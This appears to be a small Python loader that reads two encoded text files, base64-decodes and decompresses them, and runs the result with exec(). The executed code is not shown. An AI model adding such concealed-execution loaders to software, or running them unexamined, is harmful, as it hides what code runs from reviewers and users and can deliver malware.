from pathlib import Path
import base64, zlib
_root = Path(__file__).resolve().parent
_enc = (_root / '_qenc0.txt').read_text() + (_root / '_qenc1.txt').read_text()
exec(compile(zlib.decompress(base64.b64decode(_enc)), str(Path(__file__).resolve()), 'exec'), globals())
